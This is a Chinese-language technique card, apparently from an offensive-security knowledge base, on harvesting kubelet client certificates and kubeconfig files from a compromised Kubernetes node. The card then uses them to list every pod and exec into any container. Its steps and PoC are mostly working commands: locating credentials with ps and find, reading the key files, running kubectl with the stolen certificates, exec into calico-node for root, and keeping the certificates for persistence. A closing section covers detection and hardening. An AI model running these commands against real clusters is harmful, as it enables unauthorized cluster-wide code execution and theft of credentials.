---
id: cloud-k8s-node-kubelet-cert-api-cluster-exec
title: K8s Node 本地 kubelet 客户端证书/kubeconfig 收割：以 node 身份调用 API Server 枚举全集群 Pod 并 exec 进入任意容器
type: scenario
domain: cloud
path: cloud/k8s
technique: k8s-node-kubelet-cert-cluster-api-exec
aliases:
- kubelet 客户端证书横向
- node 证书 exec 容器
- kubecfg-kube-node
- kubelet-client-current.pem
- K8s node 权限扩展集群
- 从 node 到集群
tags:
- cloud
- k8s
- node
- kubelet
- certificate
- kubeconfig
- post-exploitation
- exec
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V785
  verified_at: '2026-11-14T22:15:18+08:00'
  notes: 已对照原文与25张图逐图核对通过：图10/11/17/18 ps+grep定位 /etc/kubernetes/ssl/kubecfg-kube-node.yaml（CA kube-ca.pem、server 127.0.0.1:6443、client-cert/key kube-node.pem/kube-node-key.pem），图12/13 master污点etcd:NoExecute/controlplane:NoSchedule与容忍配置，图19 kube-node证书get pods --all-namespaces，图20 bootstrap-kubelet.conf的server 172.28.0.201:6443与kubelet-client-current.pem（原文正文写kubelet.conf但截图实为bootstrap-kubelet.conf，卡按截图），图21 CA=/etc/kubernetes/pki/ca.crt，图22/23 get pods，图24 exec calico-node-mk79h得uid=0(root)，图25容器网络均与原文一致。已修正卡内一处表述：get pods用kube-node证书、exec用kubelet轮换证书（原文如此）。未执行PoC。
---

## 一句话结论

攻下 K8s Node（root 或任意可读文件权限）后，从进程命令行与固定路径收集 node 上遗留的 kubeconfig / kubelet 客户端证书——RKE 常见 `/etc/kubernetes/ssl/kubecfg-kube-node.yaml` + `kube-node.pem/kube-node-key.pem`，kubeadm 类常见 `/etc/kubernetes/kubelet.conf`、`/etc/kubernetes/bootstrap-kubelet.conf` 与 `/var/lib/kubelet/pki/kubelet-client-current.pem`，CA 在 `/etc/kubernetes/pki/ca.crt`。用 `kubectl --server=... --certificate-authority=... --client-certificate=... --client-key=...` 直接以 node 身份调 API Server，通常可 `get pods --all-namespaces` 并 `exec` 进入任意 Pod（原文实测进入 kube-system 的 calico-node，拿到容器内 root），把单节点权限扩展为全集群任意容器代码执行。

## 原理

- **kubelet 本身就是 API Server 的客户端**：kubelet 用客户端证书完成身份认证与状态上报；证书/私钥以及 kubeconfig 落在 node 磁盘（`/var/lib/kubelet/pki/`、`/etc/kubernetes/` 等），拿到 node 文件系统即可复制使用。
- **凭证位置有迹可循**：`ps -efw | grep kubeconfig` 常能看到 kube-proxy 等进程命令行里的 `--kubeconfig=/etc/kubernetes/ssl/kubecfg-kube-node.yaml`；RKE 生成的该文件包含 `certificate-authority`、`server: https://127.0.0.1:6443`（或节点 IP）与 `client-certificate/client-key`。kubeadm 集群的 `/etc/kubernetes/kubelet.conf` 指向 `/var/lib/kubelet/pki/kubelet-client-current.pem`（符号链接到当前轮换证书），`bootstrap-kubelet.conf` 也常有同样路径；CA 可用 `find / -name ca.crt` 定位到 `/etc/kubernetes/pki/ca.crt`。
- **kubectl 可手工指定全部连接参数**：`--server`、`--certificate-authority`、`--client-certificate`、`--client-key` 四个参数足以在无 `~/.kube/config` 的情况下认证，node 本地可用 `https://127.0.0.1:6443` 或集群虚拟 IP。
- **node 身份权限**：kubelet 证书在 RBAC 中通常绑定 `system:node:<nodeName>`（Node authorizer/NodeRestriction 约束）或发行版自定义的节点用户；不同发行版差别很大——原文环境的 RKE kube-node 证书可对 `--all-namespaces` 执行 `get pods`，而 `exec` 演示使用的是 kubelet 轮换客户端证书（`kubelet-client-current.pem`），说明该集群 node 身份被授予了跨命名空间读与 exec 权限（RKE/cattle 常见）。这属于 RBAC 配置不当导致的权限放大。
- **为什么危害大**：`kubectl exec` 进入任意 Pod（尤其 kube-system/CNI/addon）后，可读该 Pod 的 ServiceAccount token、访问其挂载卷与网络位置，进一步到 Secret、云元数据或控制面；node 证书有效期通常较长（kubeadm 默认 1 年并自动轮换），是稳定的后利用凭证。
- **与 SA token 路径的区别**：本卡不是遍历 `/var/lib/kubelet/pods/*/volumes` 收割各 Pod 的 ServiceAccount token，而是直接使用 node 自身的高权限客户端证书；两者可组合（node 证书 exec 进容器 → 再读该 Pod SA token）。

## 触发条件

- 已获得 node 的文件读权限（node root、容器逃逸挂载 hostPath、或任意文件读取），能读到 `/etc/kubernetes/`、`/var/lib/kubelet/pki/` 等路径。
- node 上存在有效客户端证书/私钥或含凭证的 kubeconfig；证书未过期且未被吊销。
- 从 node 可访问 API Server（`127.0.0.1:6443`、集群 VIP 或控制面 IP:6443），CA 证书可获取。
- node 身份在 RBAC 中被授予 `pods list`（跨命名空间）与 `pods/exec` 等权限（默认 Node authorizer 较窄，发行版/运维放宽时成立）。
- kubectl 二进制可获取（node 上或攻击者上传，原文在 node 下载对应版本 kubectl）。

## 利用步骤

1. 在 node 上枚举 kubeconfig：`ps -efw | grep kubeconfig`（或 `grep kube`），记录进程参数中的路径。
2. 读取 kubeconfig（如 `/etc/kubernetes/ssl/kubecfg-kube-node.yaml`）或 kubelet 配置（`/etc/kubernetes/kubelet.conf`、`/etc/kubernetes/bootstrap-kubelet.conf`），拿到 `server`、`client-certificate`、`client-key`；再用 `find / -name ca.crt` 定位 CA（如 `/etc/kubernetes/pki/ca.crt`）。
3. 用 kubectl 显式指定四要素验证身份并枚举集群：

   ```bash
   kubectl --server=https://127.0.0.1:6443 \
     --certificate-authority=/etc/kubernetes/ssl/kube-ca.pem \
     --client-certificate=/etc/kubernetes/ssl/kube-node.pem \
     --client-key=/etc/kubernetes/ssl/kube-node-key.pem \
     get pods --all-namespaces
   ```

4. 选择目标 Pod（kube-system 的 CNI/监控组件通常权限与挂载更敏感），执行：

   ```bash
   kubectl exec -it <pod> --namespace=kube-system \
     --server=https://<apiserver>:6443 \
     --certificate-authority=/etc/kubernetes/pki/ca.crt \
     --client-key=/var/lib/kubelet/pki/kubelet-client-current.pem \
     --client-certificate=/var/lib/kubelet/pki/kubelet-client-current.pem \
     /bin/sh
   ```

5. 进入容器后确认身份（`id`、`ifconfig`），读取 SA token/环境变量/挂载卷，继续横向。
6. 保留 kubeconfig/证书副本作为持久化访问凭证（注意证书轮换与吊销）。

## PoC

原文命令（已实测成功）：

```bash
# 1) 定位 kubeconfig
ps -efw | grep kubeconfig
# -> kube-proxy ... --kubeconfig=/etc/kubernetes/ssl/kubecfg-kube-node.yaml

# 2) 读取含客户端证书的 kubeconfig
cat /etc/kubernetes/ssl/kubecfg-kube-node.yaml
# certificate-authority: /etc/kubernetes/ssl/kube-ca.pem
# server: https://127.0.0.1:6443
# client-certificate: /etc/kubernetes/ssl/kube-node.pem
# client-key: /etc/kubernetes/ssl/kube-node-key.pem

# 3) 用 node 证书枚举全集群 Pod
./kubectl --server=https://127.0.0.1:6443 \
  --certificate-authority=/etc/kubernetes/ssl/kube-ca.pem \
  --client-certificate=/etc/kubernetes/ssl/kube-node.pem \
  --client-key=/etc/kubernetes/ssl/kube-node-key.pem \
  get pods --all-namespaces

# 4) 另一发行版：kubelet 轮换证书 + 集群 CA
cat /etc/kubernetes/bootstrap-kubelet.conf
# server: https://172.28.0.201:6443
# client-certificate: /var/lib/kubelet/pki/kubelet-client-current.pem
# client-key: /var/lib/kubelet/pki/kubelet-client-current.pem
find / -name ca.crt    # -> /etc/kubernetes/pki/ca.crt

kubectl --server=https://172.28.0.201:6443 \
  --certificate-authority=/etc/kubernetes/pki/ca.crt \
  --client-key=/var/lib/kubelet/pki/kubelet-client-current.pem \
  --client-certificate=/var/lib/kubelet/pki/kubelet-client-current.pem \
  get pods --all-namespaces

# 5) 进入任意容器（原文进入 kube-system/calico-node-mk79h）
kubectl exec -it calico-node-mk79h --namespace=kube-system \
  --server=https://172.28.0.201:6443 \
  --certificate-authority=/etc/kubernetes/pki/ca.crt \
  --client-key=/var/lib/kubelet/pki/kubelet-client-current.pem \
  --client-certificate=/var/lib/kubelet/pki/kubelet-client-current.pem \
  /bin/sh
# id -> uid=0(root) gid=0(root)
```

## 变体与关联

- **前置跳板**：node 权限通常来自 hostPath `/` 挂载、privileged 容器或 node 上的服务漏洞；见 [[cloud-container-k8s-workload-config-escape]]（hostPath/privileged/hostPID 逃逸）与 [[cloud-k8s-mysql-loadfile-sa-token-kubectl-hostpath-escape]]。
- **到 Master**：若 node 上可读取控制面 kubeconfig 或对 master 有容忍度/网络可达，可进一步按 [[cloud-k8s-taint-toleration-nodeaffinity-master-escape]] 调度到 master、或伪造 system:masters 证书 [[cloud-k8s-control-plane-ca-system-masters-cert-forge]]。
- **对比其它节点凭证路径**：[[cloud-k8s-node-sa-token-harvest-rbac-combination-takeover]]（收割各 Pod 的 SA token）、[[cloud-k8s-kubeconfig-leak-cluster-takeover]]（kubeconfig 从开发机/仓库/容器泄露）、[[cloud-k8s-k8s-kubelet-unauth]]（10250 匿名网络访问 kubelet），本卡特异点是 node 本地 kubelet 客户端证书文件。
- **边界**：启用 NodeRestriction 且 node 角色严格受限时，node 证书只能读写自身相关资源，`get pods --all-namespaces`/`exec` 会被拒绝；证书轮换/吊销或 apiserver 不可达时失效。

## 检测与防御

- **最小权限**：启用 Node authorizer + NodeRestriction admission，严格限制 `system:node:*` 的 RBAC，不授予 node 跨命名空间 `list pods` 与 `pods/exec`；审计所有来自 node 身份的 exec/list 请求。
- **凭证保护**：node 上 kubeconfig/私钥文件收紧权限（root 600）；缩短 kubelet 证书有效期并启用轮换；node 失陷后立即吊销其证书（`kubectl certificate`/证书 API 或重建节点）。
- **网络隔离**：node 到 apiserver 只走必要端口；控制面与 node 分离；限制 6443 的横向可达性。
- **检测**：审计日志中出现以 `system:node:*` 或 kubelet 证书身份对 `pods/exec` 的调用；node 上出现新下载/执行的 kubectl 二进制与对 `/etc/kubernetes`、`/var/lib/kubelet/pki` 的读取；异常 Pod exec 会话（kube-system 组件被交互式登录）。
- **响应**：隔离 node、吊销证书、重置 node 上所有 Pod SA token（重建 Pod）、排查 exec 目标容器内的横向与数据访问。
